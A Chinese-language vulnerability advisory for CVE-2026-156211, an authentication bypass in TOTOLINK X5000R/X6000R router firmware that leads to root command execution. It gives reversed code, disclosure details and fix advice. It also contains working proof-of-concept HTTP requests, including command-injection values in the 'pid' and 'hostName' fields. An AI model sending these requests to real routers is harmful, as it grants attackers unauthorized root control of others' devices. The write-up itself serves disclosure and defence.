# TOTOLINK X5000R 认证绕过与未授权 root 命令执行

> [English](README.md) | **中文**

> **CVE-2026-156211** · VDB-461979

> 范围说明：CVE-2026-156211 覆盖 **X5000R（9.1.0cu.2350 / 9.1.0cu.2415）**。**X6000R** 为同一 `?t=app&p=` 绕过在另一型号上的复现（见各步"X6000R 差异"注记）。

## 受影响版本

| 版本 | 验证方式 |
|---|---|
| V9.1.0cu.2415_B20250515（最新） |  动态验证：得到 `uid=0(root)` |
| V9.1.0cu.2350_B20230313 | 动态验证：得到 `uid=0(root)`；运行时有 `/userdata//product` 警告，但绕过成立 |
| V9.1.0cu.2089_B20211224（对照） | 动态验证：请求均返回 `token invalid`，不受影响 |
| X6000R V9.4.0cu.652_B20230116 | 动态验证：`?t=app&p=` 免 token 即可触达受保护接口；`setWanCfg` 注入得到 `uid=0(root)` |

固件信息：

| 版本 | SHA-256 |
|---|---|
| 2415_B20250515 | `9c61cb547aa5a813d4678868a87f323aa701c1603209220600123e98fa4b6c54` |
| 2350_B20230313 | `29206d2f24b1a9b2bdaacfaddef949046ea15b510e519d0ac765f38efbdff484` |
| X6000R 652_B20230116 | `5b6f32abd7f9b054232d6341adef79222e20c8a1bf5a831e70cd4a15d12d1fb7` |

版本信息(X5000R_2415)：

![2415 版本信息](./assets/12_version.png)

## 漏洞详情

TOTOLINK X5000R 的 Web 管理接口 `/cgi-bin/cstecgi.cgi` 支持一个给手机 App 配对用的参数：

```text
?t=app&p=<配对码>
```

程序读取设备中保存的 `AppBindCode`，并与请求里的 `p` 比较：

```c
Uci_Get_Str(6, "custom", "AppBindCode", bind);
v27 = (strcmp(p, bind) == 0);
```

从未用手机 App 配对时（包括出厂、恢复出厂），`AppBindCode` 是空字符串。此时发送 `?t=app&p=`（`p` 留空），比较结果就是“空 == 空”，`v27` 被置为真。

`v27` 为真时，任意 `topicurl` 都会直接分发，跳过 `/tmp/cookie_key` 中的 token 校验和来源 IP 校验。攻击者因此可以调用 `disconnectVPN` 等功能；该功能把 `pid` 参数直接拼进 `kill` 命令，最终以 root 权限执行任意命令。

攻击链：

```text
?t=app&p=
  -> strcmp("", "") == 0
  -> v27 = 1
  -> 任意 topicurl
  -> disconnectVPN
  -> kill %s
  -> root 命令执行
```

> **X6000R 差异**：触发参数完全相同（`?t=app&p=`），但绑定变量是 **`app_bind`**，位于 `/etc/config/system` 的 `config sys crpc`（出厂无该 option → 空串）；后端为单一 aarch64 二进制 **`/usr/sbin/shttpd`**（不是 X5000R 的 `cstecgi.cgi` + `libcscommon.so`）；被跳过的 token 存于 **`/var/cste/temp_status` 的 `session_id`**（不是 `/tmp/cookie_key`）。X6000R 上举例用的注入点是 `setWanCfg.hostName`。

前提条件：

1. **未配对（`AppBindCode` 为空）**：包括出厂、恢复出厂、以及从未用 App 配对过的设备。`/userdata/product` 不存在或没有 `AppBindCode`，`p=` 留空即可。
2. **已配对设备**：需要知道 `AppBindCode`；配对码未知时，`p=` 空绕过不成立。
3. **网络位置**：默认配置下 Web 管理面仅 LAN 可达（见下文 CVSS v3.1 一节）；如果开启远程管理或做端口映射，则可从 WAN 访问。

## 复现步骤

本文的 PoC 是最小 HTTP 请求。

### 第 1 步：确认未配对状态

`/userdata/product` 不存在或没有 `AppBindCode`，因此 `AppBindCode` 为空。

![未配对状态：没有 product 文件](./assets/09_no_product.png)

> **X6000R 差异：X6000R 不看 `/userdata/product`，而是看 `/etc/config/system` 的 `config sys crpc` —— 出厂没有 `option app_bind`，故 `app_bind` 为空。

### 第 2 步：基线请求

不带 `t=app` 请求一个非白名单 topic：

```http
POST /cgi-bin/cstecgi.cgi
Content-Type: application/json

{"topicurl":"getPasswordCfg"}
```

返回：

```json
{"errcode": -1, "errmsg": "token invalid"}
```

普通请求被 token 校验拦截。

> **X6000R 差异：同样不带 `t=app`，X6000R 用 `{"topicurl":"getSyslogCfg"}`（其 `getPasswordCfg` 属免认证白名单、不能作证据），返回 `{"errcode": -1, "errmsg": "token invalid"}`。

### 第 3 步：认证绕过

加上 `t=app&p=`：

```http
POST /cgi-bin/cstecgi.cgi?t=app&p=
Content-Type: application/json

{"topicurl":"getPasswordCfg"}
```

返回真实配置：

```json
{"admuser": ""}
```

这说明请求已经跳过认证，进入功能处理。

> **X6000R 差异：`POST /cgi-bin/cstecgi.cgi?t=app&p=` + `{"topicurl":"getSyslogCfg"}` → `{"enable": "0", "rtLogEnabled": "", "rtLogServer": "0"}`；`getWanCfg`/`getTr069Cfg` 等同样免认证可达。

### 第 4 步：未授权命令执行

调用 `disconnectVPN`，把 `pid` 参数拼成命令：

```http
POST /cgi-bin/cstecgi.cgi?t=app&p=
Content-Type: application/json

{"topicurl":"disconnectVPN","pid":"1;id>/tmp/PROOF 2>&1;#"}
```

`snprintf` 拼接后的 shell 命令为：

```sh
kill 1;id>/tmp/PROOF 2>&1;#
```

`/tmp/PROOF` 内容：

```text
uid=0(root) gid=0(root) groups=65534(nogroup),0(root)
```

> **X6000R 差异**：X6000R 用 `setWanCfg` 的 `hostName`（拼进 `echo  '%s'  > /proc/sys/kernel/hostname`，格式串 `0x42f02d`）。请求体：
>
> ```
> {"topicurl":"setWanCfg","hostName":"x'; id > /tmp/PWN; '","dhcpMtu":"1500","proto":1,"dnsMode":"0","ttlWay":"1","lcpEchoEnable":"1","clone":"0","cloneMac":"1C:F4:08:53:15:6D"}
> ```
>
> 响应 `{"success":true,...}`；`/tmp/PWN` 内容为 `uid=0(root) gid=0(root) groups=65534(nogroup),0(root)`。

### 第 5 步：反证

把 `p` 改为错误值：

```http
POST /cgi-bin/cstecgi.cgi?t=app&p=WRONG
Content-Type: application/json

{"topicurl":"disconnectVPN","pid":"1;id>/tmp/x;#"}
```

返回：

```json
{"errcode": -1, "errmsg": "token invalid"}
```

说明不是无条件放行，而是 `strcmp` 的结果。

### 第 6 步：已配对设备

将 `AppBindCode` 设为 `'BOUNDKEY'` 后：

```text
p=空      -> token invalid
p=BOUNDKEY -> {"admuser": ""}
```

已配对设备需要正确的配对码；未配对状态则可用空 `p` 绕过。

> **X6000R 差异**：把 `option app_bind 'MYSECRET'` 写进 `config sys crpc` 后：`p=空` → token invalid；`p=MYSECRET` → 返回配置；`p=错误值` → token invalid。

### 完整运行输出

![完整运行输出](./assets/07_dynamic.png)

截图中的编号是测试脚本的内部编号；`3. 未授权命令执行` 对应本文第 4 步。

> **X6000R 差异：复现脚本 `03_report/poc/repro_tapp_bypass_X6000R.sh` 在 qemu-aarch64 + `unshare -r` 真实 chroot 下跑完全部 11 项检查，退出码 0。

## 代码分析

### `t=app` 入口

![t=app 分支](./assets/01_tapp_branch.png)

```c
// ① URL 中出现 t=app
else if ( strstr(v26, "t=app") != 0 )
{
    // ② 校验第一段参数 t 的值是否为 app
    getNthValueSafe(0, v26, '&', v53, 256);
    getNthValueSafe(0, v53, '=', v48, 128);
    getNthValueSafe(1, v53, '=', v51, 128);
    if ( strcmp(v51, "app") == 0 )
    {
        // ③ 取第二段参数 p 的值
        getNthValueSafe(1, v26, '&', v53, 256);
        getNthValueSafe(0, v53, '=', v48, 128);
        getNthValueSafe(1, v53, '=', v51, 128);
        memset(v52, 0, 128);
        // ④ 读取设备保存的 AppBindCode
        Uci_Get_Str(6, "custom", "AppBindCode", v52);
        // ⑤ 空串 == 空串 -> v27 = 1
        v27 = strcmp(v51, v52) == 0;
    }
}
```

出厂设备发送 `?t=app&p=` 时，`p` 和 `AppBindCode` 都是空字符串，比较成立。

> **X6000R 差异：`main` 中 `strstr(QUERY_STRING,"t=app")`（串 `0x42c270`）→ 取 `p`（`0x42e77b`）→ `Uci_Get_Str(n,"crpc","app_bind")`（`crpc` `0x42c27f`、`app_bind` `0x42c276`）→ `strcmp(p, app_bind)`；放行后在 `0x409f70` 处直接 `blr` 调 handler，跳过 `0x40b690` 的 token 校验。

### `v27` 为真时，任意功能都放行

![v27 放行](./assets/02_v27_pass.png)

```c
// ① 白名单 topic + ② v27，只要有一个条件为真就放行
if ( strcmp(Var, "loginAuth") == 0
     || strcmp(Var, "getInitCfg") == 0
     || ... // 其余白名单 topic
     || v27 )
{
    sub_426C48(v7, Var);   // ③ 直接分发
    return 0;              // ④ 分发后立即返回
}
```

因为分发后直接 `return 0`，后面的 token 和来源 IP 校验不会执行。

### 被跳过的认证流程

![被跳过的认证](./assets/03_skipped_auth.png)

```c
// ① 正常路径读取 /tmp/cookie_key
if ( f_exists("/tmp/cookie_key") != 0 )
{
    ...
    // ② token 不匹配
    if ( *v33 == 0 || strcmp(v33, v46) != 0 )
        sub_4037B0(-1, "token invalid");
    ...
}
...
// ④ 来源 IP 校验
if ( strcmp(v45, v22) != 0 )
    sub_4037B0(-1, "host invalid");
```

`v27` 为真时，程序在分发后直接返回，不会执行到这里。

### 命令注入点：`disconnectVPN`

![命令注入点](./assets/05_rce_sink.png)

```c
// ① pid 参数完全来自请求
Var = websGetVar(a1, "pid", "");

// ② 直接拼接到 shell 命令
snprintf(v3, 256, "kill %s", Var);

// ③ CsteSystem 执行命令；CGI 以 root 权限运行
CsteSystem(v3, 0);

return sub_4038F8("0", "reserv");
```

请求中的 `pid="1;id>/tmp/PROOF 2>&1;#"` 会变成 `kill 1;id>/tmp/PROOF 2>&1;#`，分号后的 `id` 被执行。

> **X6000R 差异：X6000R 的注入点是 `setWanCfg`（函数起点 `0x423bbc`）→ `snprintf("echo  '%s'  > /proc/sys/kernel/hostname", hostName)`（`0x42f02d`）→ 经 PLT `0x404ab0` 的 `doSystem`/`CsteSystem`（→ `system`）执行；参数无转义、无过滤。

### 分发关系：`disconnectVPN` 到 `sub_410C34`

![分发关系](./assets/10_dispatch.png)

```c
// ① 加载处理函数指针；off_44130C = 0x410C35 -> sub_410C34
v3 = (int (*)(int))off_44130C;

// ② 匹配 topicurl
if ( strcmp(v10, aDisconnectvpn, 64) == 0 )
    // ③ 调用处理函数
    return v3(v9);
```

`off_44130C` 的值为 `0x410C35`。最低位是 MIPS 的函数模式标记，实际入口为 `sub_410C34`。

### `CsteSystem` 如何执行命令

![CsteSystem 伪代码](./assets/11_cstesystem.png)

```c
if ( v4 == 0 )
{
    v10[2] = a1;                       // ① 命令
    v10[0] = &aSh_0[...];              // argv[0] = "sh"
    v10[1] = (char *)&off_EF78[...];
    v10[3] = 0;                        // argv 结束
    if ( a2 != 0 )
        off_21390(&aSystemS[...]);     // ② system 相关
    off_211F4(&aBinSh[...], v10);      // ③ execv("/bin/sh", argv)
    off_21110(127);                    // ④ exit(127)
}
```

字符串表可以确认 `aBinSh` 就是 `/bin/sh`：

![字符串表](./assets/11b_binsh.png)

| 符号 | 值 | 说明 |
|---|---|---|
| `aBinSh` | `/bin/sh` | `execv` 的程序路径 |
| `aSystemS` | `[system]: %s\n` | 相关 system 调用 |
| `aFork_0` | `fork` | 进程创建 |

因此 `CsteSystem` 最终执行的是 `/bin/sh -c <命令>`。

### `sub_410C34` 对 `CsteSystem` 的调用

![调用点](./assets/06_cste_xrefs.png)

 `sub_410C34+30` 就是 `sub_410C34` 调用 `CsteSystem` 的位置。

## 影响

- **权限**：未授权攻击者可以以 root 身份执行任意命令。
- **范围**：绕过对任意 `topicurl` 生效，不限于 `disconnectVPN`；大量管理功能可被未授权调用，例如 `setWanCfg`、`setUpgradeFW`、`UploadCustomModule`、`deleteVpnUser` 等。
- **机密性**：可读取设备配置、账号、VPN 密钥等。
- **完整性**：可修改网络配置、写入文件、升级固件。
- **可用性**：可终止进程、重启设备、破坏服务。

前提是设备未配对（`AppBindCode` 为空），或攻击者已知配对码。已配对且配对码未知时，本文路径不成立。

## CVSS v3.1

默认配置（Web 管理面仅 LAN 可达）：

```text
CVSS:3.1/AV:A/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H
Base Score: 8.8 (High)
```

如果设备开启远程管理或做了端口映射：

```text
CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H
Base Score: 9.8 (Critical)
```

| 指标 | 值 | 说明 |
|---|---|---|
| AV | A（默认）/ N（远程管理） | 默认 Web 管理面仅 LAN；`/etc/config/csfw` 中 `remote` 规则为 `enable 0` |
| AC | L | 一个请求即可触发；除未配对状态外无额外条件 |
| PR | N | 不需要任何凭据 |
| UI | N | 不需要用户交互 |
| S | U | 影响同一组件 |
| C / I / A | H / H / H | root 命令执行 |

说明：固件 `/etc/config/csfw` 中：

```text
config rule remote
    option enable     0
    option port       8081
```

默认远程管理关闭，因此默认按 `AV:A` / 8.8 评分。这与 CVE-2024-34921 对 2350 `disconnectVPN` 的 `AV:A` / 8.8 评分一致。如果设备开启远程管理（或配置了端口映射），则按 `AV:N` / 9.8。

## 披露状态

- **报送**：2026-12-04 通过电子邮件向 TOTOLINK（Zioncom）反馈该漏洞；截至本文发布，尚未收到厂商回复。
- **CVE 流程**：VulDB 受理（Submit #1139503）→ 收录为 VDB-461979 → 分配 **CVE-2026-156211**（CWE-287 Improper Authentication）。
- **时间线**：2026-12-04 报厂商 → 2026-12-19 CVE 预留（dateReserved）→ 2026-12-20 正式发布（datePublished；NVD 入库约晚 1 天）。
- **覆盖范围**：以 CVE 记录为准，仅 **X5000R** `9.1.0cu.2350_B20230313` / `9.1.0cu.2415_B20250515`（不含 2089，也不含 X6000R）。**X6000R** 为同一 `?t=app&p=` 绕过在另一型号上的复现，不在本 CVE 范围内。
- **评分口径**：官方 VulDB/CNA 评为 **10.0**（`AV:N`、`S:C`，CVSS:3.1 / 4.0 / v2.0 均为 10.0）；本文自评为 **8.8**（默认仅 LAN，`AV:A`）/ **9.8**（开启远程管理，`AV:N`，`S:U`）。差异在于作用域与网络可达性假设。
- **Credits**：finder = 潘荣轩；reporter / analyst = RXPan。

如厂商回复将更新本文。

## 引用链接

**CVE 官方**
- cve.org：https://www.cve.org/CVERecord?id=CVE-2026-156211
- MITRE CVE JSON：https://cveawg.mitre.org/api/cve/CVE-2026-156211
- NVD：https://nvd.nist.gov/vuln/detail/CVE-2026-156211

**VulDB**
- 条目：https://vuldb.com/vuln/461979
- CTI：https://vuldb.com/vuln/461979/cti
- 提交 #1139503：https://vuldb.com/submit/1139503

**复现与证据**
- GitHub 仓库（X5000R + X6000R 复现代码与证据）：https://github.com/Rxlls/IOT_TOTOLINK

**厂商**
- TOTOLINK 官网：https://www.totolink.net/

## 与公开漏洞区别


| CVE | 版本 / 组件 | 类型 | 认证要求 / CVSS | 与本文的区别 |
|---|---|---|---|---|
| **本文漏洞** | X5000R 2415/2350 / `t=app` + 空 `AppBindCode` | 认证绕过 | 无（未配对）/ 8.8（默认） | 任意 topic → root RCE；根因是认证绕过，不是单个 handler 注入 |
| CVE-2024-34921 | 2350 / `disconnectVPN` | 命令注入 | AV:A / PR:N（8.8） | 下游 handler；2350 上该 handler 已评为 PR:N，但本文绕过是独立根因，且影响其他 topic |
| CVE-2025-9934 | 2415 / `sub_410C34`（`pid`） | 命令注入 | PR:L（6.3） | 下游 handler；本文绕过使 2415 上该 handler 变为未授权 |
| CVE-2025-13184 | X5000R / `action=telnet` | 未授权开启 telnet | 未授权（9.8） | 不同入口，不涉及 `t=app` |
| CVE-2023-31569 | `setWanCfg` | 命令注入 | — | 不同 handler，不涉及 `t=app` |
| CVE-2024-42744 | `setModifyVpnUser` | 命令注入 | — | 不同 handler，不涉及 `t=app` |

上述 CVE 都是下游 handler 注入或其他入口；没有任何条目提到 `t=app` / `AppBindCode`。2415 上 CVE-2025-9934 为 PR:L，本文绕过使其变为未授权；2350 上 CVE-2024-34921 已是 PR:N，该 handler 的增量有限，但绕过本身是独立根因，且对其他 topic 同样生效。

其他 TOTOLINK X5000R 问题（如 CVE-2023-33485、CVE-2024-42736/42737、CVE-2021-45735）属于溢出、已认证注入或明文登录等，入口和根因均不同。


## 修复建议
> **X6000R 对应**：第 1 条即"`app_bind` 为空时拒绝 `t=app`"；第 5 条即"对 `hostName` 等进入 shell 的参数做白名单/转义，优先 `execve` 参数数组"。


1. `AppBindCode` 为空时，拒绝 `t=app` 请求，视为“未配对”。
2. `t=app` 通道只允许 App 专用的最小 topic 白名单，不要复用管理面分发。
3. 对 App 通道同样强制 token 和来源 IP 校验，或使用独立的签名机制。
4. 将 `setAppBind` 移出免认证白名单，并校验绑定口令。
5. 对 `pid` 等进入 shell 的参数做白名单或转义，优先使用 `execve` 参数数组而不是拼接字符串。

## 关键程序地址

以下地址基于 2415_B20250515 的 IDA 分析；

| 地址 | 对象 | 说明 |
|---|---|---|
| `0x402A08` | `main` | 入口 |
| `0x40315E` | `main` | `strstr(v26, "t=app")` 调用点 |
| `0x40323C` | `main` | `Uci_Get_Str(..., "AppBindCode", ...)` |
| `0x40324A` | `main` | `strcmp(p, AppBindCode)` |
| `0x403256` | `main` | 保存 `v27` |
| `0x402C10` | `main` | `v27` 分支判断（跳转到早部分发） |
| `0x402B76` | `main` | 早部分发 `sub_426C48`（白名单 / `v27` 路径） |
| `0x40329A` | `main` | 正常认证后的 `sub_426C48` 分发 |
| `0x426C48` | `sub_426C48` | topic 分发函数 |
| `0x426E52` | `sub_426C48+0x20A` | `disconnectVPN` 字符串比较 |
| `0x44130C` | `off_44130C` | 处理函数指针；值为 `0x410C35` |
| `0x410C34` | `sub_410C34` | `disconnectVPN` 处理函数 |
| `0x410C64` | `sub_410C34+0x30` | 调用 `CsteSystem` |
| `0x8098` | `CsteSystem`（`libcscommon.so`） | 实际入口；符号地址 `0x8099`，最低位为 microMIPS 标记 |
